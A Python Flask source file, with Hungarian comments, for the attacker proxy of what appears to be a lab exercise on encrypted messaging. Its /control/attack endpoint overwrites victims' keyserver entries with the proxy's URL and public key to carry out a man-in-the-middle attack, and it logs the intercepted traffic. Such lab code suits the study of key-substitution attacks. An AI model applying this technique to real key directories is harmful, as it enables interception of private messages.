"""A tamado proxy Flask-appja (2.1 vegpontok + /control/attack, 5.)."""
from __future__ import annotations

import os
import threading
from functools import wraps

from flask import Flask, Response, jsonify, request

from common import httpio
from common.envelope import parse_envelope
from common.logbook import LogBook
from common.rsa_oaep import generate_keypair, pub_to_wire
from attacker.proxy import ProxyCore


def create_app() -> Flask:
    app = Flask(__name__)
    state = {
        "public_url": os.environ.get("PUBLIC_URL", "http://localhost:8003"),
        "token": os.environ.get("CONTROL_TOKEN", ""),
    }
    log = LogBook("attacker")
    priv = generate_keypair()
    state["priv"] = priv
    core = ProxyCore(priv, log, httpio.post_inbox)
    state["core"] = core

    def require_token(fn):
        @wraps(fn)
        def wrapper(*a, **k):
            if request.headers.get("X-Control-Token") != state["token"]:
                return jsonify({"error": "unauthorized"}), 401
            return fn(*a, **k)
        return wrapper

    @app.post("/inbox")
    def inbox():
        try:
            env = parse_envelope(request.get_json(silent=True))
        except ValueError:
            return jsonify({"error": "bad request"}), 400
        threading.Thread(target=core.handle, args=(env,), daemon=True).start()
        return jsonify({"status": "accepted"}), 202

    @app.post("/control/attack")
    @require_token
    def control_attack():
        body = request.get_json(silent=True) or {}
        keyserver = body["keyserver"]
        victims = body["victims"]
        mode = body.get("mode", "passive")
        # 1) elkapjuk az aldozatok valodi rekordjat, mielott felulirnank
        real = {v: httpio.lookup(keyserver, v) for v in victims}
        # 2) felulirjuk: proxy URL + proxy pubkulcs az aldozatok neve ala
        proxy_pub = pub_to_wire(priv.publickey())
        for v in victims:
            httpio.register(keyserver, v, state["public_url"], proxy_pub)
        if mode == "passive":
            core.configure_passive(real)
        log.event(None, f"attack mode={mode} victims={victims}")
        return jsonify({"status": "attacking"}), 200

    @app.get("/log")
    @require_token
    def getlog():
        return Response(log.text(), mimetype="text/plain")

    return app


if __name__ == "__main__":
    create_app().run(host="0.0.0.0", port=int(os.environ.get("PORT", 8003)), threaded=True)
